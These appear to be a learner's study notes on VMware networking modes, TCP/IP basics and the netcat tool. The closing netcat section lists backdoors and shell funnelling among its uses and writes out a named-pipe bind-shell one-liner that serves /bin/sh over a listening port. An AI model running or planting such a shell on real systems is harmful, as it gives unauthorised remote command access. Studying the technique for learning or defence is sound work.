# VMWare Networking

## Networking Options

- Bridged
  - Public IP address
  - VMNET0, the virtual interface, is directly connected to the internet
- NAT
  - Most likely the default
  - Network Address Translation
  - Remaps private IP address to a public one
  - Imagine the network adapter is hooked up to a router
    - VMNET8 is typically the interface that is the &quot;router&quot;
- Host-Only
  - Virtual interface not connected to the Internet
  - Connected to host but not the Internet
    - Can only communicate to the host
- Don&#39;t use the VMWare Virtual Network Editor unless absolutely necessary
- Ip -br a
  - Lists out the IP addresses on the interface
- If you change to bridged from NAT, you will be assigned a new IP address
  - Gives you a public address

# TCP/IP &amp; netcat

TCP

- Transmission Control Protocol
- Most web traffic utilizes TCP
- TCP introduces concept of ports [1-65535]
  - Ports 80, 443, 22, 21

Understanding TCP/IP

- Two parts of a phone number
  - Area code and local number
- TCP/IP operate similarly
  - IP Address – area code
  - TCP port – Local number
  - 90.0.0.33 : 5000
  - Identify unique communication channel
- Establishing a TCP connection
  - Open port
  - Listening on that port
- TCP-IP Communication
  - Query DNS server for IP address
  - DNS server listening
  - Client also needs a port to be open
- Things to Remember
  - Client server model
    - Client initiates connection
    - Server accepts connection
  - Successful Connection
    - Client must connect to the correct port number
    - Server must have port open and listening

# Netcat

- Command line tool for communicating through TCP or UDP
- Uses include:
  - Sending files or data between machines
  - Create backdoors
  - Funnel command shells
  - Port redirection
  - Port scanners/listeners
- Works on Windows, Linux, MacOS
- Remote Shell on Linux
  - FIFO
    - Named pipe
    - Special file for storage to read or write contents
  - Some distros do not support -e
  - Create a fifo
    - Mkfifo /tmp/fifo
  - Initiate plumping
    - Cat /tmp/fifo | bin/sh -I 2\&gt;&amp;1 | nc -l 12345\&gt; /tmp/fifo
  - Receive command from remote machine, pass into FIFO buffer, the shell executes the command, the output it pushed to netcat to go to the remote machine